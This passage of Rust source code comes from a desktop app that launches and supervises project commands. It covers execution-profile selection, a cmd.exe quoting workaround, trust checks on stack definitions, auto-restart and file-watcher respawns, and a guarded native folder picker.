            .filter_map(|s| s.runnable_hash().map(|h| (s.folder.clone(), h)))
            .collect();
        if served.is_empty() {
            return Err(
                "no stack runner command of this project serves a stack definition, so its jobs are not under the project's trust"
                    .to_owned(),
            );
        }
        let hash = crate::stack_trust::project_trust_hash(
            &file_hash,
            &stacks,
            ScanConfigSource::of(&root, &yml).as_ref(),
            &crate::stack_trust::command_scripts(&root, &yml.processes),
        );
        let trusted = self
            .inner
            .lock()
            .ok()
            .and_then(|i| i.store.as_ref().map(|s| trusted_content(s, id, &hash)))
            .unwrap_or(false);
        if !trusted {
            return Err(
                "the project's stack definition is not the one you trusted; trust the project again before its jobs run"
                    .to_owned(),
            );
        }
        Ok(served)
    }

    fn store<'a>(&'a self) -> Result<std::sync::MutexGuard<'a, Inner>, ControlError> {
        let inner = self
            .inner
            .lock()
            .map_err(|_| ControlError::Internal("projects state poisoned".to_owned()))?;
        if inner.store.is_none() {
            return Err(ControlError::Internal(
                "projects store not initialized".to_owned(),
            ));
        }
        Ok(inner)
    }

    /// A stored project's (name, root) for an agent spawn's cwd and
    /// `agent_instructions`. `None` for an unknown id or an uninitialized
    /// store.
    pub fn project_root(&self, id: u32) -> Option<(String, PathBuf)> {
        let inner = self.store().ok()?;
        let store = inner.store.as_ref()?;
        store.get(id).map(|p| (p.name.clone(), p.path.clone()))
    }

    /// The project's stored "scan for secrets before launching an agent"
    /// override, `None` when it follows the app setting.
    pub fn secret_scan_pref(&self, id: u32) -> Option<bool> {
        let inner = self.store().ok()?;
        inner.store.as_ref()?.get(id).and_then(|p| p.secret_scan)
    }

    /// The cwd roots a working directory may fall under (see [`crate::roots`]):
    /// for `Some(id)` that project's directory plus its git worktrees, for
    /// `None` every OPEN project's; plus, for `source: Some(id)`, the extra
    /// roots that source asked for when it was trusted. A source's roots
    /// were approved for that source alone: never for another source's
    /// actions, nor for a spawn through the control API (`source: None`).
    /// Worktree listings are cached per open project and refreshed after
    /// [`WORKTREE_CACHE_TTL`] or a project-file reload; git runs off the
    /// lock.
    pub fn cwd_roots(&self, project_id: Option<u32>, source: Option<&str>) -> Vec<Root> {
        // Pass 1, under the lock: the directories and which caches are stale.
        let (mut roots, stale, sources): (Vec<Root>, Vec<(u32, PathBuf)>, Sources) = {
            let Ok(inner) = self.inner.lock() else {
                return Vec::new();
            };
            let mut roots = Vec::new();
            let mut stale = Vec::new();
            let mut consider =
                |id: u32, root: &Path, runtime: Option<&ProjectRuntime>, name: String| {
                    roots.push(Root::new(root, RootKind::Project { id, name }));
                    match runtime.and_then(|r| r.worktrees.as_ref()) {
                        Some(cache) if cache.listed_at.elapsed() < WORKTREE_CACHE_TTL => {
                            roots.extend(
                                cache
                                    .paths
                                    .iter()
                                    .map(|p| Root::new(p, RootKind::Worktree { project_id: id })),
                            );
                        }
                        _ if runtime.is_some() => stale.push((id, root.to_path_buf())),
                        _ => {}
                    }
                };
            match project_id {
                Some(id) => {
                    if let Some(p) = inner.store.as_ref().and_then(|s| s.get(id)) {
                        consider(id, &p.path, inner.runtimes.get(&id), p.name.clone());
                    }
                }
                None => {
                    for (id, runtime) in &inner.runtimes {
                        let name = inner
                            .store
                            .as_ref()
                            .and_then(|s| s.get(*id))
                            .map(|p| p.name.clone())
                            .unwrap_or_default();
                        consider(*id, &runtime.root, Some(runtime), name);
                    }
                }
            }
            (roots, stale, inner.sources.clone())
        };
        // Pass 2, off the lock: list the stale ones and store the result.
        for (id, root) in stale {
            let Some(paths) = crate::roots::git_worktrees(&root) else {
                continue;
            };
            roots.extend(
                paths
                    .iter()
                    .map(|p| Root::new(p, RootKind::Worktree { project_id: id })),
            );
            if let Ok(mut inner) = self.inner.lock() {
                if let Some(runtime) = inner.runtimes.get_mut(&id) {
                    runtime.worktrees = Some(WorktreeCache {
                        paths,
                        listed_at: Instant::now(),
                    });
                }
            }
        }
        // Lock order projects → sources: the projects lock is released here.
        if let Some(source) = source {
            for (source_id, path) in sources.trusted_roots() {
                if source_id == source {
                    roots.push(Root::new(path, RootKind::Source { source_id }));
                }
            }
        }
        roots
    }

    /// Forget a project's worktree listing so the next cwd check lists again
    /// (a worktree was just added or removed by something the app ran).
    pub fn invalidate_worktrees(&self, id: u32) {
        if let Ok(mut inner) = self.inner.lock() {
            if let Some(runtime) = inner.runtimes.get_mut(&id) {
                runtime.worktrees = None;
            }
        }
    }
}

/// Wall-clock ms for the project-model lifecycle (fake-able there, real here).
/// One clock reading for the whole workspace — see `term_core::actor::epoch_ms`
/// (its never-zero clamp is the `last_output_ms` sentinel and is harmless
/// here: a lifecycle timestamp of 0 vs 1 ms after the epoch is the same lie).
fn now_ms() -> u64 {
    epoch_ms()
}

/// Project-file commands run through the execution profile (see the module doc
/// for why this differs from the interactive `default_shell()`).
///
/// Makes the profile a SETTING (`default_exec_profile`) instead of a
/// hardcode. Two builtin names keep the behavior exactly — `"cmd"`
/// (`cmd /C <command>`) and `"sh"` (`sh -c <command>`) — and one of them is
/// the platform default, so the out-of-the-box behavior is unchanged. Any
/// other value names a SHELL PROFILE; that profile's PROGRAM (its own args
/// are dropped — a profile line like `powershell.exe -NoLogo` is an
/// interactive invocation, not a command runner) is invoked with the flag
/// this heuristic picks:
///
/// - program file stem "powershell" or "pwsh" → `-NoLogo -Command <command>`
/// - program file stem "cmd"                  → `/C <command>`
/// - anything else (bash/zsh/sh/…)            → `-c <command>`
///
/// EXACT file-stem matching: substring matching handed
/// `cmder` cmd's `/C`. Still a heuristic for hand-entered shells; a real fix
/// would be a per-profile exec-flag field in the settings schema (candidate
/// refactor, NOT done here).
///
/// The profile lookup deliberately IGNORES the enable toggle — the pane
/// scopes that toggle to the new-terminal menu ("disabling a profile hides
/// it from the new-terminal menu, it does not retire it as the project-file
/// runner"), and a disabled runner silently downgrading to `cmd /C` would
/// be a surprise.
pub(crate) fn execution_command(command: &str, settings: &Settings) -> (String, Vec<String>) {
    let profile_name = settings.default_exec_profile.as_str();
    let is_builtin = profile_name == EXEC_PROFILE_CMD || profile_name == EXEC_PROFILE_SH;
    if !is_builtin {
        if let Some(profile) = settings.profile(profile_name) {
            let (program, _profile_args) = split_command_line(&profile.command);
            if !program.is_empty() {
                let stem = Path::new(&program)
                    .file_stem()
                    .map(|s| s.to_string_lossy().to_ascii_lowercase())
                    .unwrap_or_default();
                let mut args: Vec<String> = match stem.as_str() {
                    "powershell" | "pwsh" => {
                        vec!["-NoLogo".to_owned(), "-Command".to_owned()]
                    }
                    "cmd" => vec!["/C".to_owned()],
                    _ => vec!["-c".to_owned()],
                };
                args.push(command.to_owned());
                return (program, args);
            }
        }
    }
    // Builtins are honored EXPLICITLY (the pane offers both on every
    // platform): the platform default only decides what an untouched config
    // uses. An unknown profile name (or one with an empty command line)
    // falls back to the platform builtin.
    match profile_name {
        EXEC_PROFILE_SH => ("sh".to_owned(), vec!["-c".to_owned(), command.to_owned()]),
        EXEC_PROFILE_CMD => ("cmd".to_owned(), vec!["/C".to_owned(), command.to_owned()]),
        _ if cfg!(windows) => ("cmd".to_owned(), vec!["/C".to_owned(), command.to_owned()]),
        _ => ("sh".to_owned(), vec!["-c".to_owned(), command.to_owned()]),
    }
}

/// A resolved command: the program, its arguments, and the extra environment
/// it runs with.
pub(crate) type ProcessCommand = (String, Vec<String>, Vec<(String, String)>);

/// Program, args and extra env for one project or workspace command. A list
/// command runs its first word directly with the rest as arguments: no
/// execution profile, no quote indirection, nothing re-parsed. A shell line
/// goes through the execution profile, with the cmd.exe quote indirection
/// applied when that profile is cmd.
pub(crate) fn process_command(
    command: &CommandLine,
    settings: &Settings,
) -> Result<ProcessCommand, String> {
    if let Some(words) = command.argv() {
        let (program, args) = words
            .split_first()
            .filter(|(program, _)| !program.trim().is_empty())
            .ok_or_else(|| "command must not be blank".to_owned())?;
        return Ok((program.clone(), args.to_vec(), Vec::new()));
    }
    let (program, args) = execution_command(&command.display(), settings);
    let (args, env) = cmd_quote_indirection(&program, args);
    Ok((program, args, env))
}

/// Resolve a process's spawn spec: execution profile + contained working_dir +
/// yml env merged over inherited (the actor applies `spec.env` last). A
/// working_dir that escapes the project root fails THIS process, not the
/// project.
fn build_spec(def: &ProcessDef, root: &Path, settings: &Settings) -> Result<PtySpec, String> {
    let cwd = match def.resolve_working_dir(root)? {
        Some(dir) => dir,
        None => root.to_path_buf(),
    };
    let (command, args, indirection_env) = process_command(&def.command, settings)?;
    Ok(PtySpec {
        command,
        args,
        cwd: Some(cwd),
        env: def
            .env
            .iter()
            .map(|(k, v)| (k.clone(), v.clone()))
            .chain(indirection_env)
            .collect(),
        cols: 80,
        rows: 24,
        handoff: None,
        run_as: None,
    })
}

/// Env var carrying a project command to `cmd.exe` when it contains double
/// quotes (Windows only). CreateProcessW argument quoting turns an embedded
/// `"` into `\"`, which `cmd /C` does NOT unescape (it is not a
/// CommandLineToArgvW consumer) — the child then sees the backslashes
/// (`py -c "import x"` → python: unterminated string literal, 2026-08-30).
/// Passing the text through an env var keeps it off the CreateProcess line
/// entirely: `cmd /C call %CHAPPA_CMD%` expands it verbatim at parse time,
/// and `call` gives the expanded text its own `%VAR%` expansion pass so a
/// command's own variables still resolve. Commands without quotes keep the
/// plain `/C <command>` form (identical behaviour to before).
pub const CMD_INDIRECTION_VAR: &str = "CHAPPA_CMD";

pub(crate) fn cmd_quote_indirection(
    program: &str,
    args: Vec<String>,
) -> (Vec<String>, Vec<(String, String)>) {
    let is_cmd = Path::new(program)
        .file_stem()
        .map(|s| s.to_string_lossy().eq_ignore_ascii_case("cmd"))
        .unwrap_or(false);
    let needs =
        is_cmd && args.len() == 2 && args[0].eq_ignore_ascii_case("/c") && args[1].contains('"');
    if !needs {
        return (args, Vec::new());
    }
    let command = args.into_iter().nth(1).unwrap_or_default();
    (
        vec![
            "/C".to_owned(),
            "call".to_owned(),
            format!("%{CMD_INDIRECTION_VAR}%"),
        ],
        vec![(CMD_INDIRECTION_VAR.to_owned(), command)],
    )
}

/// Emit one `project://process_status` event (the process-row lifecycle
/// source for the frontend; the registry's `term://status` stays the
/// per-terminal source).
fn emit_status(
    app: &AppHandle,
    project_id: u32,
    name: &str,
    status: ProcessStatus,
    exit_code: Option<i32>,
    term_id: Option<TermId>,
) {
    emit_process_status(app, project_id, name, status, exit_code, term_id, false);
}

/// [`emit_status`], saying whether a clean stop is under way (the row reads
/// "Stopping…" until the event that says it is over).
fn emit_process_status(
    app: &AppHandle,
    project_id: u32,
    name: &str,
    status: ProcessStatus,
    exit_code: Option<i32>,
    term_id: Option<TermId>,
    stopping: bool,
) {
    let _ = app.emit(
        "project://process_status",
        &serde_json::json!({
            "project_id": project_id,
            "name": name,
            "status": status.as_str(),
            "exit_code": exit_code,
            "term_id": term_id,
            "stopping": stopping,
        }),
    );
}

/// Begin a run for command `name` of project `id`: the command's record id
/// (assigned on first use), a fresh run uuid, the store head and the ledger
/// row — all BEFORE the terminal exists, so the binding handed to the
/// registry names a run the store already knows. Callers hold the projects
/// lock. `None` (logged) when the store cannot be written: the command still
/// runs, this run just leaves no record.
fn begin_command_run(inner: &mut Inner, id: u32, name: &str) -> Option<RecordBinding> {
    let store = inner.store.as_mut()?;
    let record_id = match store.ensure_command_record_id(id, name) {
        Ok(record_id) => record_id,
        Err(e) => {
            log::warn!("`{name}`: no record for this run: {e}");
            return None;
        }
    };
    let run_uuid = match crate::control_http::random_hex(16) {
        Ok(uuid) => uuid,
        Err(e) => {
            log::warn!("`{name}`: no record for this run: cannot generate a run uuid: {e}");
            return None;
        }
    };
    let run = Run::begin(run_uuid.clone(), now_ms(), TailKind::Text);
    if let Err(e) = store.begin_run(&record_id, run.clone()) {
        log::warn!("`{name}`: run {run_uuid} not recorded: {e}");
        return None;
    }
    if let Err(e) = inner
        .ledger
        .insert(&record_id, Some(id), RecordKind::Command, &run)
    {
        log::warn!("`{name}`: ledger row for run {run_uuid} not written: {e}");
    }
    Some(RecordBinding {
        record_id,
        run_uuid,
    })
}

/// Wire one process's terminal spawn up with its auto_restart / watcher hooks.
/// `root` is an OWNED clone of the project root so the caller never holds a
/// `&ProjectRuntime` alongside the `&mut ProcessRuntime` it also passes
/// (borrow discipline). `term_id` is the registry key to (re)use — the first
/// spawn allocates it, respawns reuse it. `record` is this run's binding
/// ([`begin_command_run`], taken before `proc` was borrowed). Callers hold
/// the projects lock.
#[allow(clippy::too_many_arguments)]
fn spawn_process(
    registry: &Registry,
    app: &AppHandle,
    projects: Arc<Mutex<Inner>>,
    sources: &Sources,
    project_id: u32,
    name: &str,
    root: PathBuf,
    settings: &Settings,
    proc: &mut ProcessRuntime,
    record: Option<RecordBinding>,
) -> Result<TermId, String> {
    // The stack runner learns which definition the person trusted on its
    // command line (it runs nothing under any other), and the gitleaks
    // configs (the project's own with its trusted hash, and the one from
    // Settings), so its scans use the app's rules.
    let mut spec = if crate::stack_trust::is_stack_serve(&proc.def) {
        build_spec(
            &crate::stack_trust::launch_def(
                &proc.def,
                proc.trusted_definition.as_deref(),
                &settings.secret_scan_config,
                &proc.scan_config,
            )?,
            &root,
            settings,
        )?
    } else {
        build_spec(&proc.def, &root, settings)?
    };
    // A source gets its loopback address and a fresh token for THIS launch,
    // through the same env the yml variables take (the actor applies
    // `spec.env` over the inherited environment). New on every respawn, so a
    // restarted source proves itself again. The stack runner gets its token
    // and its proof key over an inherited pipe instead, never in its
    // environment, where other processes of the user could read them.
    let is_source = proc.def.is_source();
    if is_source {
        let runner = crate::stack_trust::is_stack_runner(&proc.def);
        let launch = sources.prepare_launch(project_id, &root, name, runner)?;
        spec.env.extend(launch.env());
        spec.handoff = launch.handoff();
        let cwd = spec.cwd.clone().unwrap_or_else(|| root.clone());
        let folder = crate::sources::launch_folder_of(&cwd, &spec.args);
        // One stack runner per folder: a folder the workspace's runner (or
        // another project's) serves now is refused, naming that runner.
        if crate::stack_trust::is_stack_serve(&proc.def) {
            let who = format!(
                "the stack runner `{name}` of the project at {}",
                root.display()
            );
            if let Err(e) = sources.claim_stack_folder(&root, name, &who, &folder) {
                sources.launch_failed(&root, name, &e);
                return Err(e);
            }
        }
        sources.set_launch_folder(&root, name, folder);
        // What it runs is read now and the launch is turned into the
        // guarded one (Node's permission model, or the whole folder in the
        // trust); a malformed declaration starts nothing.
        let guarded = crate::sources::SourceCommand::of(&proc.def)
            .and_then(|command| sources.guard_launch(&root, name, &root, &command, &mut spec));
        if let Err(e) = guarded {
            sources.launch_failed(&root, name, &e);
            return Err(e);
        }
    }
    let channel = proc
        .channel
        .clone()
        .ok_or_else(|| format!("process `{name}` has no frames channel"))?;
    // Project terminals get the same spawn-time settings as
    // interactive ones (both are also live-settable afterwards).
    let cfg = actor_config(spec, None, settings);
    proc.generation += 1;
    proc.spawned_at = Instant::now();
    // A new run supersedes any stop of the previous one.
    proc.stopping = false;
    proc.lifecycle.on(ProcessEvent::Spawned, now_ms());

    // The FIRST spawn arms the restart_when_changed consumer thread, which
    // takes ownership of the receiver; later respawns (auto_restart, watcher)
    // reuse that same long-lived thread.
    let start_watcher = proc.watcher_rx.is_some() && !proc.watcher_started;
    if start_watcher {
        proc.watcher_started = true;
    }
    let projects_for_handler = projects.clone();
    let on_exit = make_exit_handler(
        registry.clone(),
        app.clone(),
        projects,
        project_id,
        name.to_owned(),
        proc.generation,
        is_source,
    );
    let record_id = record.as_ref().map(|r| r.record_id.clone());
    // The entry is this project's command from birth (never a plain
    // terminal, not even for the moment before a later attribution).
    let created = registry.start_command(
        CommandOwner::Project(project_id),
        proc.term_id,
        cfg,
        Arc::new(ChannelSink::new(channel, app.clone())),
        Some(app.clone()),
        name.to_owned(),
        Some(on_exit),
        record,
    );
    let term_id = match created {
        Ok(term_id) => term_id,
        Err(e) => {
            if is_source {
                sources.launch_failed(&root, name, &e);
            }
            return Err(e);
        }
    };
    proc.term_id = Some(term_id);
    if is_source {
        // From here the source is retried while its process runs (up to
        // READY_TIMEOUT); the registry row is just "starting" meanwhile.
        sources.launched(&root, name, term_id);
    }
    // A command: a stop gives it the grace period to clean up.
    registry.set_graceful_stop(term_id);
    // Every successful project-process create — first spawn AND
    // auto-restart/watcher respawn (both funnel through here) — broadcasts
    // `term://created` so a webview that does not already know the terminal
    // can adopt it into a rail row.
    emit_created(
        &AppCreatedBroadcast(app.clone()),
        CreatedEvent {
            term_id,
            name: name.to_owned(),
            kind: "process",
            project_id: Some(project_id),
            agent_tool_id: None,
            run_as: None,
            parent_process_id: None,
            record_id,
            last_run: registry.run_head(term_id),
            record_kind: None,
        },
    );
    if start_watcher {
        let rx = proc
            .watcher_rx
            .take()
            .expect("start_watcher implies a receiver");
        start_watcher_consumer(
            projects_for_handler,
            registry.clone(),
            app.clone(),
            project_id,
            name.to_owned(),
            rx,
        );
    }
    emit_status(
        app,
        project_id,
        name,
        ProcessStatus::Starting,
        proc.exit_code,
        Some(term_id),
    );
    Ok(term_id)
}

/// The pump's exited-event hook: update the project lifecycle, and when an
/// auto_restart process dies (not user-stopped) schedule a backoff respawn.
/// The respawn itself runs on a separate thread so this hook never blocks the
/// pump.
fn make_exit_handler(
    registry: Registry,
    app: AppHandle,
    projects: Arc<Mutex<Inner>>,
    project_id: u32,
    process_name: String,
    spawn_generation: u32,
    is_source: bool,
) -> ExitHandler {
    Arc::new(move |term_id, code, success| {
        // A source's last output, read before any lock is taken: a start
        // that failed shows it in its error.
        let tail = is_source.then(|| source_exit_tail(&registry, term_id));
        let restart_plan = {
            let mut inner = match projects.lock() {
                Ok(inner) => inner,
                Err(_) => return, // poisoned: nothing left to manage
            };
            if inner.shutting_down {
                return;
            }
            let sources = inner.sources.clone();
            let runtime = match inner.runtimes.get_mut(&project_id) {
                Some(runtime) => runtime,
                None => return,
            };
            let root = runtime.root.clone();
            let proc = match runtime.processes.get_mut(&process_name) {
                Some(proc) => proc,
                None => return,
            };
            // The exit of a run that was stopped, restarted or replaced since
            // (the hook runs off the pump, so it can arrive after that) is
            // not news: the newer state stands.
            if proc.generation != spawn_generation {
                return;
            }
            proc.exit_code = code;
            let status = proc
                .lifecycle
                .on(ProcessEvent::Exited { success }, now_ms());
            emit_status(&app, project_id, &process_name, status, code, proc.term_id);
            // Restartable: auto_restart is set, this exit is not a user stop
            // (term_id would already be gone — stop takes it), and the process
            // isn't in the stopped state. The generation captured here is the
            // contract the scheduled respawn checks after the backoff sleep.
            let restartable =
                proc.lifecycle.status() != ProcessStatus::Stopped && proc.term_id.is_some();
            let auto = proc.def.auto_restart && restartable;
            // A source that failed to start is started once more, through
            // the same respawn an auto_restart takes.
            let retry = match &tail {
                Some(tail) if proc.def.is_source() => {
                    sources.process_exited(&root, &process_name, code, tail, !auto && restartable)
                        == crate::sources::ExitOutcome::Retry
                }
                _ => false,
            };
            let plan = if auto {
                let delay = proc.backoff.delay();
                proc.backoff.record_failure();
                Some((delay, proc.generation))
            } else if retry {
                Some((crate::sources::START_RETRY_DELAY, proc.generation))
            } else {
                None
            };
            // The status just moved (exited/failed): a `control_start` parked
            // on a spawn that died immediately gets its answer now.
            inner.notify_changed();
            plan
        };
        if let Some((delay, generation)) = restart_plan {
            let projects = projects.clone();
            let registry = registry.clone();
            let app = app.clone();
            let process_name = process_name.clone();
            std::thread::spawn(move || {
                std::thread::sleep(delay);
                respawn_process(
                    &registry,
                    &app,
                    &projects,
                    project_id,
                    &process_name,
                    generation,
                    &mut || {},
                );
            });
        }
    })
}

/// One auto-restart / watcher respawn. Runs on its own thread (backoff sleep
/// or watcher consumer), locking the projects state fresh. `generation` is
/// the value the scheduling side captured; a user stop/start since then (or a
/// second signal) supersedes this respawn.
///
/// The run being replaced is stopped cleanly first, with the restart grace
/// period ([`crate::stop_plans::restart`]: Ctrl+C, then everything the run
/// started is killed at its end; a run that already exited has what it
/// left behind swept the same way: a daemonized child keeps its port
/// otherwise), and
/// only then does the new run start. No lock is held while that waits.
/// `absorb` is called right before the start: restart signals that came in
/// during the stop are covered by this start.
fn respawn_process(
    registry: &Registry,
    app: &AppHandle,
    projects: &Arc<Mutex<Inner>>,
    project_id: u32,
    process_name: &str,
    generation: u32,
    absorb: &mut dyn FnMut(),
) {
    // Decide, and mark the restart, under the lock.
    let (term_id, live, status, exit_code, plan) = {
        let mut inner = match projects.lock() {
            Ok(inner) => inner,
            Err(_) => return, // poisoned: nothing left to manage
        };
        if inner.shutting_down {
            return;
        }
        let settings = inner.settings.snapshot();
        let Some(proc) = inner
            .runtimes
            .get_mut(&project_id)
            .and_then(|r| r.processes.get_mut(process_name))
        else {
            return;
        };
        if proc.generation != generation {
            return; // superseded by a user action
        }
        if proc.lifecycle.status() == ProcessStatus::Stopped {
            return; // stopped-by-user never restarts
        }
        if proc.stopping || proc.restarting.is_some() {
            return; // a stop or a restart under way is not stacked on
        }
        let Some(term_id) = proc.term_id else {
            return; // never started: nothing to respawn
        };
        let live = live_term(proc).is_some();
        let plan = crate::stop_plans::restart(&settings, proc.def.stop_grace);
        proc.restarting = Some(generation);
        // A run still going reads "Stopping…" during its grace, and a start
        // asked for meanwhile waits for it.
        proc.stopping = live;
        let (status, exit_code) = (proc.lifecycle.status(), proc.exit_code);
        inner.notify_changed();
        (term_id, live, status, exit_code, plan)
    };
    if live {
        emit_process_status(
            app,
            project_id,
            process_name,
            status,
            exit_code,
            Some(term_id),
            true,
        );
    }
    let end = registry.close_gracefully(term_id, &plan, Arc::new(StopControl::new()));
    if let GracefulStop::Ended(end) = end {
        log::info!(
            "`{process_name}` restarting: the previous run ended ({})",
            end.as_str()
        );
    }

    let mut inner = match projects.lock() {
        Ok(inner) => inner,
        Err(_) => return,
    };
    let shutting_down = inner.shutting_down;
    let Some(proc) = inner
        .runtimes
        .get_mut(&project_id)
        .and_then(|r| r.processes.get_mut(process_name))
    else {
        return;
    };
    // The restart is over either way; it is ours to clear unless something
    // since took the process over (and cleared it).
    let ours = proc.restarting == Some(generation);
    if ours {
        proc.restarting = None;
    }
    let start = ours && proc.generation == generation && !shutting_down;
    if !start {
        // A Stop during the grace turned this restart into that stop: the
        // stop's end is this stop's end. Anything else that took over (a
        // reload, a close, a start) has already settled the row.
        drop(inner);
        if live {
            finish_stop(
                &Projects {
                    inner: projects.clone(),
                },
                app,
                project_id,
                process_name,
                term_id,
                end,
            );
        }
        return;
    }
    proc.stopping = false;
    // Signals that came in while the old run stopped are for this start.
    absorb();
    // Clone the pieces we need BEFORE taking `&mut proc` again (borrow
    // discipline: never hold `&ProjectRuntime` alongside
    // `&mut ProcessRuntime`).
    let Some(root) = inner.runtimes.get(&project_id).map(|r| r.root.clone()) else {
        return;
    };
    // Settings are re-read on every respawn, so an exec-profile change takes
    // effect on the next restart without reopening the project.
    let settings = inner.launch_settings();
    // Every respawn is a NEW run of the same record, begun before the
    // terminal (and before `proc` is borrowed mutably).
    let record = begin_command_run(&mut inner, project_id, process_name);
    let sources = inner.sources.clone();
    let Some(proc) = inner
        .runtimes
        .get_mut(&project_id)
        .and_then(|r| r.processes.get_mut(process_name))
    else {
        return;
    };
    let _ = spawn_process(
        registry,
        app,
        projects.clone(),
        &sources,
        project_id,
        process_name,
        root,
        &settings,
        proc,
        record,
    );
    // A fresh term_id / generation for a process someone may be waiting on.
    inner.notify_changed();
}

/// Feed the debounced restart signals of `rx` to `restart`, one restart at
/// a time. A restart takes a while (the old run's grace period), and the
/// signals that arrive meanwhile are covered by the run it is about to
/// start: `restart` gets a way to take them off the channel right before
/// that start, so a burst of file changes ends in one start, of the latest
/// files. Ends when the channel disconnects.
fn consume_restarts(rx: &Receiver<()>, mut restart: impl FnMut(&mut dyn FnMut())) {
    while rx.recv().is_ok() {
        restart(&mut || while rx.try_recv().is_ok() {});
    }
}

/// ONE consumer thread per process, armed at first spawn. Each debounced
/// restart signal stops + respawns the process through the same
/// generation-checked path the auto_restart backoff uses, so a user action
/// during the debounce window wins. The thread ends when the project closes:
/// dropping `RestartWatcher` disconnects the signal channel.
fn start_watcher_consumer(
    projects: Arc<Mutex<Inner>>,
    registry: Registry,
    app: AppHandle,
    project_id: u32,
    process_name: String,
    rx: Receiver<()>,
) {
    std::thread::spawn(move || {
        consume_restarts(&rx, |absorb| {
            // Capture the generation at signal time: a stop that lands after
            // the debounce but before this thread locks still supersedes.
            let (generation, held) = match projects.lock() {
                Ok(inner) => {
                    let rt = inner.runtimes.get(&project_id);
                    let proc = rt.and_then(|r| r.processes.get(&process_name));
                    // A source restarts on its watched files only while
                    // what it runs is trusted by content: the restart reads
                    // its files again, and a source that is waiting for
                    // review (or never said what it runs) stays as it is.
                    let held = match (rt, proc) {
                        (Some(r), Some(p)) if p.def.is_source() => {
                            !inner.sources.is_content_trusted(&r.root, &process_name)
                        }
                        _ => false,
                    };
                    (proc.map(|p| p.generation), held)
                }
                Err(_) => return,
            };
            let Some(generation) = generation else { return };
            if held {
                log::info!(
                    "`{process_name}`: files changed, but the source is not trusted by content; not restarted"
                );
                return;
            }
            respawn_process(
                &registry,
                &app,
                &projects,
                project_id,
                &process_name,
                generation,
                absorb,
            );
        });
    });
}

/// One ticker: processes that have been alive ≥500ms with no output graduate
/// from starting → running (the part of the status mapping the registry's
/// first-frame transition doesn't cover — silent daemons produce no frame).
fn spawn_ticker(projects: Arc<Mutex<Inner>>) {
    std::thread::spawn(move || loop {
        std::thread::sleep(Duration::from_millis(200));
        let now = now_ms();
        let mut inner = match projects.lock() {
            Ok(inner) => inner,
            Err(_) => continue,
        };
        if inner.shutting_down {
            return;
        }
        let app = match inner.app.clone() {
            Some(app) => app,
            None => continue,
        };
        let mut graduated = false;
        for (project_id, runtime) in inner.runtimes.iter_mut() {
            for (name, proc) in runtime.processes.iter_mut() {
                if proc.lifecycle.status() == ProcessStatus::Starting
                    && !proc.stopping
                    && proc.spawned_at.elapsed() >= Duration::from_millis(RUNNING_AFTER_MS)
                {
                    let status = proc.lifecycle.tick(now);
                    graduated = true;
                    emit_status(
                        &app,
                        *project_id,
                        name,
                        status,
                        proc.exit_code,
                        proc.term_id,
                    );
                }
            }
        }
        if graduated {
            inner.notify_changed(); // starting → running is a status change
        }
    });
}

// ---- commands ---------------------------------------------------------------

/// `[{id, name, path, icon}]` — the switcher dropdown rows.
#[tauri::command]
pub fn list_projects(projects: State<'_, Projects>) -> Result<Vec<ProjectInfoDto>, String> {
    let inner = projects.store()?;
    let store = inner.store.as_ref().unwrap();
    Ok(store.list().iter().map(ProjectInfoDto::from).collect())
}

/// At most one native picker per process. Two pickers open at once — a
/// second Browse click while the first dialog was still coming up — crashed
/// the process with heap corruption inside the OS text-services layer, which
/// both dialog threads initialise against shared state. The gate turns the
/// second request into an immediate "cancelled" (`None`), which the frontend
/// already handles; the slot frees itself when the first pick returns,
/// however it returns (chosen, cancelled, or panicked).
pub struct PickerGate(AtomicBool);

/// Held for the lifetime of one picker; dropping it reopens the gate.
pub struct PickerSlot<'a>(&'a PickerGate);

impl Default for PickerGate {
    fn default() -> Self {
        Self::new()
    }
}

impl PickerGate {
    pub const fn new() -> Self {
        PickerGate(AtomicBool::new(false))
    }

    /// `None` when a picker is already open.
    pub fn claim(&self) -> Option<PickerSlot<'_>> {
        self.0
            .compare_exchange(false, true, Ordering::AcqRel, Ordering::Acquire)
            .is_ok()
            .then_some(PickerSlot(self))
    }
}

impl Drop for PickerSlot<'_> {
    fn drop(&mut self) {
        self.0 .0.store(false, Ordering::Release);
    }
}

pub(crate) static PICKER_GATE: PickerGate = PickerGate::new();

/// Open the OS folder picker and answer the chosen directory as a PLAIN path
/// string (never a `file://` URI — the frontend feeds it straight back into
/// `add_project`, which does `Path::new(&path)`). `None` = the user cancelled,
/// or a picker is already open (see `PickerGate`).
///
/// `tauri-plugin-dialog` is wired on the Rust side plus the capability only;
/// the npm package is deliberately NOT installed, so ipc.ts stays the only
/// Tauri surface. This command IS that surface.
///
/// The picker is OWNED by the calling window: it opens centred over the app
/// and in front of it, and the OS disables the owner for the dialog's
/// lifetime, so the Browse button cannot be pressed again while it is up. An
/// unowned picker could open behind the app window and read as "nothing
/// happened", inviting exactly the second click the gate exists to absorb.
///
/// ASYNC + blocking pool, deliberately: a synchronous `#[tauri::command]`
/// runs on the MAIN thread, and `blocking_pick_folder` parks its calling
/// thread on a channel while the dialog runs on the platform's UI loop —
/// parked main thread ⇒ deadlock/frozen UI. An async command runs on the
/// async runtime; the park itself still belongs on the blocking pool, not a
/// tokio worker. Resolving the owner handle also round-trips through the
/// main thread, which is only safe from off it.
#[tauri::command]
pub async fn pick_directory(
    window: tauri::Window,
    title: Option<String>,
    start: Option<String>,
) -> Option<String> {
    use tauri_plugin_dialog::DialogExt;
    let slot = PICKER_GATE.claim()?;
    tauri::async_runtime::spawn_blocking(move || {
        // Moved in so the slot is released when the pick returns, on every
        // path out of this closure.
        let _slot = slot;
        let mut builder = window.dialog().file().set_parent(&window);
        if let Some(title) = title {
            builder = builder.set_title(title);
        }
        // A remembered start dir that no longer exists would make some
        // platform pickers open at an arbitrary place (or fail); skip it
        // unless it is a real directory.
        if let Some(start) = start {
            let dir = PathBuf::from(start);
            if dir.is_dir() {
                builder = builder.set_directory(dir);
            }
        }
        builder
            .blocking_pick_folder()
            .and_then(|picked| picked.into_path().ok())
            .map(|p| p.display().to_string())
    })
    .await
    .ok()
    .flatten()
}

/// Register a directory as a project: accepts ANY directory —
/// bare or not — with `chappa.yml` as the project file. `chappa.yml` in the
/// directory is adopted (name/icon/defs); a bare directory is a valid empty
/// project and gains a file only once a command is added. `icon` comes from
/// the project file when one exists.
///
/// `name` is the user's explicit choice from the add-project modal.
/// When it is `None` — or blank after trimming — the name is derived EXACTLY
/// as it was before: the yml's `name`, else the directory name.
///
/// Re-adding an already-registered directory WITH an explicit name applies it
/// as a rename to the stored row (`ProjectStore::rename`) — silently keeping
/// the old name after the user typed a new one read as a broken rename
